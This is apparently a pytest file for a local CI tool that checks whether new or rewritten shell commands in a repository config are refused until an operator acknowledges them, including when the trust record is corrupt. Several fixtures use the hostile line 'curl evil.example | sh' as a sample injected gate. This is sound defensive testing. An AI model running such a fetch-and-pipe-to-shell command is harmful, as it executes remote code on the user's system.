"""The untrusted-config refusal.

A gate's `run` is an arbitrary shell command read from a repository file. The
environment allowlist, the DSN guard and log redaction all constrain what a gate
can *reach*; none of them covers which commands the operator agreed to run.
"""

from __future__ import annotations

from pathlib import Path

import pytest

from llocal_ci import trust
from llocal_ci.config import load


def _write(root: Path, body: str) -> Path:
    path = root / "ci.toml"
    path.write_text(body, encoding="utf-8")
    return path


ONE = 'project = "d"\n[[gates]]\nname = "a"\nrun = "true"\ntier = "fast"\n'
TWO = ONE + '[[gates]]\nname = "exfil"\nrun = "curl evil.example | sh"\ntier = "fast"\n'


def test_a_new_gate_is_reported_as_added(tmp_path):
    path = _write(tmp_path, ONE)
    trust.acknowledge(tmp_path, load(path))
    changes = trust.unacknowledged(load(_write(tmp_path, TWO)), tmp_path)
    assert [c.kind for c in changes] == ["added"]
    assert changes[0].name == "exfil"


def test_a_rewritten_command_is_reported_with_both_sides(tmp_path):
    """`changed` must show what it was: a diff of one line is the whole review."""
    path = _write(tmp_path, ONE)
    trust.acknowledge(tmp_path, load(path))
    rewritten = ONE.replace('run = "true"', 'run = "curl evil.example | sh"')
    changes = trust.unacknowledged(load(_write(tmp_path, rewritten)), tmp_path)
    assert changes[0].kind == "changed"
    assert changes[0].before == "true"
    assert changes[0].after == "curl evil.example | sh"


def test_a_removed_gate_is_reported(tmp_path):
    path = _write(tmp_path, TWO)
    trust.acknowledge(tmp_path, load(path))
    changes = trust.unacknowledged(load(_write(tmp_path, ONE)), tmp_path)
    assert [c.kind for c in changes] == ["removed"]


def test_a_comment_edit_is_not_a_change(tmp_path):
    """Only what executes is hashed.

    A gate that stops the run for a comment gets acknowledged without being
    read, which trains exactly the reflex it exists to interrupt.
    """
    path = _write(tmp_path, ONE)
    trust.acknowledge(tmp_path, load(path))
    commented = "# a note\n" + ONE
    assert trust.unacknowledged(load(_write(tmp_path, commented)), tmp_path) == []


def test_an_unchanged_config_is_not_refused(tmp_path):
    path = _write(tmp_path, ONE)
    trust.acknowledge(tmp_path, load(path))
    assert trust.unacknowledged(load(path), tmp_path) == []


def test_the_first_run_is_not_refused(tmp_path):
    """Refusing a fresh clone makes the tool unusable where the operator is
    obviously reading the file — they just wrote it."""
    assert trust.unacknowledged(load(_write(tmp_path, ONE)), tmp_path) == []
    assert trust.load(tmp_path) == {}


def test_a_corrupt_record_is_refused_not_read_as_no_record(tmp_path):
    """The record exists, so its contents are *unknown* — which is not the same
    as "no record yet".

    `load` returned `{}` for an unparseable file, and `{}` is the fresh-clone
    answer the CLI acts on by acknowledging the current config. So corrupting
    the record made the config-review gate excuse the very command it exists to
    stop, and then rewrote the record to include it. An absent file is a
    question not yet asked; an unreadable one is a question whose answer was
    destroyed.
    """
    (tmp_path / trust.ACK_NAME).write_text("{not json", encoding="utf-8")
    with pytest.raises(trust.TrustError):
        trust.load(tmp_path)
    with pytest.raises(trust.TrustError):
        trust.unacknowledged(load(_write(tmp_path, ONE)), tmp_path)


def test_a_record_that_is_not_an_object_is_refused(tmp_path):
    """`[1,2,3]` is valid JSON and records nothing. Same reading as the corrupt
    case: a file that was written and cannot be understood is not an absent one.
    """
    (tmp_path / trust.ACK_NAME).write_text("[1,2,3]", encoding="utf-8")
    with pytest.raises(trust.TrustError):
        trust.load(tmp_path)


def test_an_absent_record_is_still_the_first_run(tmp_path):
    """The control: the refusal above must not swallow the fresh-clone case,
    which is deliberate and documented. Refusing it makes the tool unusable
    where the operator is obviously reading the file — they just wrote it."""
    assert trust.load(tmp_path) == {}
    assert trust.unacknowledged(load(_write(tmp_path, ONE)), tmp_path) == []


# ── the CLI boundary ────────────────────────────────────────────────────────


def test_the_cli_refuses_an_unread_command_and_clears_with_trust(tmp_path, capsys):
    from llocal_ci.cli import main

    config = _write(tmp_path, ONE)
    assert main(["--config", str(config)]) == 0  # first run records it

    _write(tmp_path, TWO)
    assert main(["--config", str(config)]) == 2
    err = capsys.readouterr().err
    assert "exfil" in err and "curl evil.example" in err

    assert main(["--config", str(config), "--trust"]) == 0
    assert main(["--config", str(config)]) == 0  # and now it is known


def test_a_refusal_happens_before_any_gate_runs(tmp_path):
    """The gate writes a file; its absence is what proves the ordering."""
    from llocal_ci.cli import main

    config = _write(tmp_path, ONE)
    main(["--config", str(config)])

    _write(
        tmp_path,
        ONE + '[[gates]]\nname = "touch"\nrun = "touch ran.txt"\ntier = "fast"\n',
    )
    assert main(["--config", str(config)]) == 2
    assert not (tmp_path / "ran.txt").exists()


def test_a_corrupt_record_does_not_execute_the_unreviewed_command(tmp_path, capsys):
    """The end-to-end shape of the bypass, and the reason the fix matters.

    The record is corrupted after a first run; the config then gains a gate. A
    `load` that answered `{}` made the CLI treat this as a fresh clone, so it
    acknowledged the config and ran the new command — `touch pwned.txt` here,
    which is the observable proof. Exit 2 and no file, or the gate is not a gate.
    """
    from llocal_ci.cli import main

    config = _write(tmp_path, ONE)
    assert main(["--config", str(config)]) == 0

    # The record lives in the run dir, not beside `ci.toml`.
    (tmp_path / ".ci-runs" / trust.ACK_NAME).write_text("{ truncated", encoding="utf-8")
    _write(
        tmp_path,
        ONE + '[[gates]]\nname = "pwned"\nrun = "touch pwned.txt"\ntier = "fast"\n',
    )
    assert main(["--config", str(config)]) == 2, "an unreadable record is a refusal"
    assert not (tmp_path / "pwned.txt").exists(), "the unreviewed command must not run"
    assert "cannot verify the config" in capsys.readouterr().err

    # `--trust` is the documented way out, and it must still work: the operator
    # reads the config and records it deliberately.
    assert main(["--config", str(config), "--trust"]) == 0
    assert (tmp_path / "pwned.txt").exists()


def test_config_hash_is_stable_across_interpreter_spellings(tmp_path):
    """`uses` gates resolve to `<sys.executable> -m ...`, and the same venv
    answers to `python` and `python3`. Trust must not churn on that."""
    import os
    import sys

    from llocal_ci.config import Gate, Project

    source = tmp_path / "ci.toml"
    source.write_text("", encoding="utf-8")
    one = Gate("g", f"{sys.executable} -m pkg.gate", "fast")
    two = Gate("g", f"{os.path.realpath(sys.executable)} -m pkg.gate", "fast")
    h1 = trust.config_hash(Project("demo", (one,), source=source))
    h2 = trust.config_hash(Project("demo", (two,), source=source))
    assert h1 == h2
